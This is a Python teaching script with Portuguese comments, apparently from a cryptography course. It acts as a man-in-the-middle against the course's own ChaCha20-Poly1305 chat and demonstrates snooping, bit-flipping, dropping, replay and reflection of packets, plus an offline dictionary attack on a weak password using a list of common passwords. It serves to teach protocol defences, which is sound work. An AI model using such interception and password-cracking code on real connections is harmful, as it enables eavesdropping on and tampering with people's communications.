import socket
import threading

from cryptography.exceptions import InvalidTag

from cripto import derivar_chave, TAMANHO_SALT
from protocolo import desmontar_pacote
from chat import receber_exato, meu_ip, PORTA

# ATACANTE NO MEIO DO CAMINHO (man-in-the-middle)
#
#   B  --->  atacante (porta 5001)  --->  A (porta 5000)
#
# O B conecta no atacante achando que é o A, e o atacante conecta no A.
# Tudo o que um manda, passa pelo atacante antes de chegar no outro.
# Do meio do caminho ele pode ver, alterar, apagar, repetir e devolver
# pacotes. O objetivo é mostrar o que o ChaCha20-Poly1305 + o nosso
# protocolo conseguem barrar, e o que NÃO conseguem (senha fraca).

PORTA_ATACANTE = 5001

# Senhas comuns que o ataque de dicionário vai testar.
# Na vida real a lista teria milhões de senhas vazadas.
DICIONARIO = [
    "123456", "12345678", "123456789", "senha", "senha1", "senha12", "senha123",
    "admin", "qwerty", "abc123", "111111", "brasil", "amor", "teste", "password",
    "iloveyou", "flamengo", "corinthians", "palmeiras", "gremio", "102030",
    "minhasenha", "ifmg", "formiga", "chacha20", "segredo", "000000", "asdf",
]

salt = b""
capturados = []
# Lista com todos os pacotes que passaram: (direção, corpo).
# Direção "B->A" = o B mandou para o A; "A->B" = o contrário.

acao_pendente = ""
# O que fazer com a PRÓXIMA mensagem que passar: "", "alterar" ou "apagar".

trava = threading.Lock()
# Duas threads (uma para cada direção) e o menu mexem nas mesmas variáveis
# e nos mesmos sockets. A trava garante que um espere o outro terminar,
# senão dois pacotes poderiam sair misturados no mesmo socket.

conexoes = {}
# conexoes["A"] = socket ligado ao A; conexoes["B"] = socket ligado ao B.


def destino_de(direcao: str) -> str:
    # "B->A" -> o destino é "A"; "A->B" -> o destino é "B"
    return direcao[-1]


def origem_de(direcao: str) -> str:
    # "B->A" -> quem enviou foi "B"
    return direcao[0]


def enviar(para: str, corpo: bytes) -> bool:
    # Monta de novo o pacote ([tamanho 4][corpo]) e envia para "A" ou "B".
    # Devolve False se a conexão com esse lado já caiu.
    try:
        with trava:
            conexoes[para].sendall(len(corpo).to_bytes(4, "big") + corpo)
        return True
    except OSError:
        print("Não deu para enviar: a conexão com", para, "já foi encerrada.")
        return False


def repassar(direcao: str):
    # Roda numa thread: lê os pacotes de um lado e repassa para o outro.
    global acao_pendente
    origem = conexoes[origem_de(direcao)]
    while True:
        try:
            tamanho = int.from_bytes(receber_exato(origem, 4), "big")
            corpo = receber_exato(origem, tamanho)
        except OSError:
            print("\n[" + direcao + "] conexão encerrada")
            break

        with trava:
            numero = len(capturados)
            capturados.append((direcao, corpo))
            acao = acao_pendente
            acao_pendente = ""
            # A ação vale só para UMA mensagem: depois de usar, limpa.

        contador = int.from_bytes(corpo[5:13], "big")
        # O nonce vai em claro, então o atacante vê o contador.
        print("\n[" + direcao + "] pacote", numero, "capturado:", len(corpo), "bytes, contador", contador)

        if acao == "apagar":
            print("   -> APAGADO: não foi repassado")
            continue
        if acao == "alterar":
            alterado = bytearray(corpo)
            alterado[13] = alterado[13] ^ 1
            # corpo = [remetente 1][nonce 12][cifrado...]: a posição 13 é o
            # primeiro byte do cifrado. O XOR com 1 inverte 1 bit.
            corpo = bytes(alterado)
            print("   -> ALTERADO: 1 bit do cifrado foi invertido")

        if not enviar(destino_de(direcao), corpo):
            break


def espionar():
    # Mostra o que o atacante consegue ver de cada pacote.
    if not capturados:
        print("Nenhum pacote capturado ainda.")
        return
    print("O que passa pela rede (o atacante vê tudo isto):")
    print("salt (em claro):", salt.hex())
    for numero, (direcao, corpo) in enumerate(capturados):
        # enumerate: devolve o número da posição junto com cada item
        remetente = corpo[0:1].decode()
        contador = int.from_bytes(corpo[5:13], "big")
        cifrado = corpo[13:]
        print(numero, "|", direcao, "| remetente", remetente, "| contador", contador,
              "| cifrado+tag:", cifrado.hex())
    print("Remetente, contador e tamanho ficam visíveis, mas o TEXTO não:")
    print("sem a chave, o cifrado é só uma sequência de bytes embaralhados.")


def escolher_pacote():
    # Pergunta o número de um pacote capturado e devolve (direção, corpo).
    espionar()
    try:
        numero = int(input("Número do pacote: "))
        return capturados[numero]
    except (ValueError, IndexError):
        print("Número inválido.")
        return None


def replay():
    # Reenvia um pacote VERDADEIRO, sem mudar nada, para o mesmo destino.
    # A tag continua válida: quem tem que barrar é o contador.
    escolhido = escolher_pacote()
    if escolhido:
        direcao, corpo = escolhido
        if enviar(destino_de(direcao), corpo):
            print("Pacote reenviado para", destino_de(direcao), "(replay). Olhe a tela dele.")


def reflexao():
    # Devolve um pacote para QUEM o enviou. Ex.: uma mensagem do A volta para o A.
    # A tag também continua válida: quem barra é a conferência do remetente.
    escolhido = escolher_pacote()
    if escolhido:
        direcao, corpo = escolhido
        if enviar(origem_de(direcao), corpo):
            print("Pacote devolvido para", origem_de(direcao), "(reflexão). Olhe a tela dele.")


def dicionario():
    # Ataque OFFLINE: o atacante tem o salt e um pacote cifrado, então pode
    # testar senhas no próprio computador, sem ninguém perceber.
    # Para cada senha: deriva a chave (igual ao chat) e tenta decifrar.
    # Se a tag conferir, achou a senha.
    if not salt or not capturados:
        print("Preciso do salt e de pelo menos 1 pacote (espere o chat começar).")
        return
    direcao, corpo = capturados[0]
    # O primeiro pacote é a confirmação (CHAT-OK), que sempre existe.
    print("Testando", len(DICIONARIO), "senhas (cada uma leva ~0,4 s por causa do scrypt)...")
    for tentativa in DICIONARIO:
        chave = derivar_chave(tentativa, salt)
        try:
            desmontar_pacote(chave, corpo)
        except InvalidTag:
            continue  # senha errada: a tag não conferiu, tenta a próxima
        print("SENHA ENCONTRADA:", tentativa)
        print("Agora o atacante lê todas as mensagens capturadas:")
        for direcao, c in capturados:
            try:
                remetente, contador, mensagem = desmontar_pacote(chave, c)
                print("  ", direcao, "| contador", contador, "|", mensagem)
            except (InvalidTag, ValueError):
                print("  ", direcao, "| (pacote alterado, não decifra)")
        return
    print("Nenhuma senha da lista serviu. Com uma senha forte, o ataque falha.")


if __name__ == '__main__':
    ip_a = input("IP do A (o chat do A já tem que estar esperando): ").strip()

    servidor = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    servidor.bind(("0.0.0.0", PORTA_ATACANTE))
    servidor.listen(1)
    print("Esperando o B conectar na porta", PORTA_ATACANTE, "...")
    print("No B, digite o IP:", meu_ip() + ":5001", "(ou 127.0.0.1:5001 se for neste mesmo computador)")
    conexoes["B"], endereco = servidor.accept()
    servidor.close()
    print("B conectou:", endereco)

    conexoes["A"] = socket.create_connection((ip_a, PORTA))
    # create_connection: atalho para criar o socket e fazer o connect
    print("Conectado ao A. Agora estou no meio dos dois.")

    salt = receber_exato(conexoes["A"], TAMANHO_SALT)
    conexoes["B"].sendall(salt)
    # O salt vai em claro: o atacante guarda e repassa sem ninguém notar.
    print("salt capturado:", salt.hex())

    threading.Thread(target=repassar, args=("A->B",), daemon=True).start()
    threading.Thread(target=repassar, args=("B->A",), daemon=True).start()

    menu = """
--- ATAQUES ---
1 Espionar (ver os pacotes capturados)
2 Alterar 1 bit da próxima mensagem
3 Apagar a próxima mensagem
4 Replay (reenviar um pacote antigo)
5 Reflexão (devolver um pacote para quem enviou)
6 Ataque de dicionário na senha
0 Sair"""
    while True:
        print(menu)
        try:
            opcao = input("Opção: ").strip()
        except (EOFError, KeyboardInterrupt):
            break
        if opcao == "1":
            espionar()
        elif opcao == "2":
            acao_pendente = "alterar"
            print("A próxima mensagem (de qualquer lado) vai ser alterada.")
        elif opcao == "3":
            acao_pendente = "apagar"
            print("A próxima mensagem (de qualquer lado) vai ser apagada.")
        elif opcao == "4":
            replay()
        elif opcao == "5":
            reflexao()
        elif opcao == "6":
            dicionario()
        elif opcao == "0":
            break

    for c in conexoes.values():
        c.close()
    print("Atacante encerrado.")
